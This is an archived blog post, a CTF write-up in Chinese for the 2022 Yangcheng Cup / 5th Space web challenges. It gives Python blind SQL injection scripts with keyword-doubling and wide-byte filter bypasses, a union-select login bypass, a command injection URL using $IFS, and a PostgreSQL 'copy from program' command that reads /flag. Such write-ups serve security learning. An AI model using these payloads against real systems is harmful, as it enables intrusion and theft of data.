---
title: 2022羊城杯web→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/7bmeIZWPa
published_at: '2022-09-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 第五空间
license: 版权归原作者所有
content_hash: sha256:1bdd0365d73b9a0082ba0c00c9add1a986090db3bb63cf213a807553b4ec5550
---

> **原文标题**：2022羊城杯web→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/7bmeIZWPa>
> **发布日期**：2022-09-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

phar略

# 5_easylogin

```
import requests
flag=""
for i in range(1, 1000):
    min = 30
    max = 130
    mid = (min + max)
    while (min < max):
        payload = ("admin\xdf'^(ascii(substr((seselectlect group_concat(schema_name) from infoselectrmation_schema.schemata)," + str(i) + ",1))<" + str(mid) + ")#").replace(" ", "\x09")
        #payload=("admin\xdf'^(ascii(substr((seselectlect group_concat(table_name) from infoselectrmation_schema.tables where table_schema in(database())),"+str(i)+",1))<"+str(mid)+")#").replace(" ","\x0a")
        #payload = ("admin\xdf'^(ascii(substr((seselectlect group_concat(column_name) from infoselectrmation_schema.columns where TABLE_SCHEMA in (database()))," + str(i) + ",1))<" + str(mid) + ")#").replace(" ", "\x09")
        #payload = ("admin\xdf'^(ascii(substr((seselectlect load_file(0x2f666c6167))," + str(i) + ",1))<" + str(mid) + ")#").replace(" ", "\x09")
        data = {"username": payload,
                "password": "1"}
        #print(data["username"].replace("\x0a"," "))

        res = requests.post(url="http://39.105.13.61:10808/login.php", data=data,
                            proxies={"http": "http://127.0.0.1:8080/"}).text
        #print(res)
        if ("密码不正确" in res):

            min = mid + 1
        else:
            max = mid

        mid = (min + max) // 2
    flag += chr(mid-1)
    print(flag)
```

跑出来密码不对。

union select都会替换为空。

构造admin%df'%09uunionnion%09seselectlect%091,2,0x6563636263383765346235636532666532383330386664396632613762616633%23对应password的md5

![image-20220919125806566](https://c.img.dasctf.com/images/2022919/1663563485326-bb254b77-319e-46b0-9877-a282aeeb91c5.png)

# 5_web_Eeeeasy_SQL

```
import requests
flag="0x"
for a  in range(1,1000):
    for i in range(30,130):
        payload="or(case when (binary username>"+flag+str(hex(i))[2:]+") then 1 else 9223372036854775807+1 end)#".replace(" ","\x09")
        #0x473176655f5930755f405f4b33795f37305f3933375f66313467212120       G1ve_Y0u_@_K3y_70_937_f14g!!
        data={"username":"1\\","password":payload}
        res=requests.post(url="http://39.107.75.148:31945/api/api.php?command=php",data=data,allow_redirects=False,proxies={"http":"http://127.0.0.1:8080"}).text
        if(res==""):
            flag+=str(hex(i-1))[2:]
            print(str(hex(i)))
            print(flag)
            break
```

跑出来账号密码不对。要多个!和少个s

```
Flag_Accoun
G1ve_Y0u_@_K3y_70_937_f14g!!!
```

![image-20220919125659819](https://c.img.dasctf.com/images/2022919/1663563426248-96c2be1e-ac50-4de1-92f1-79873cc78777.png)

过滤/flag。/proc/self/root/flag绕过

# 5_web_letmeguess_1

admin admin123

```
http://47.94.151.201:12107/index.php?ip=aaa%0ac\d$IFS$9ky\lin%0aca\t$IFS$9*
```

# 5_cloudsql

```
psql -h39.105.13.61 -p5432 -Uctf -d template1
ctf
```

```
create table s (data text);copy s from program 'cat /flag';select * from s;
```

下一篇：
[2022羊城杯web→](https://guokeya.github.io/post/AN3c3cvtg/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
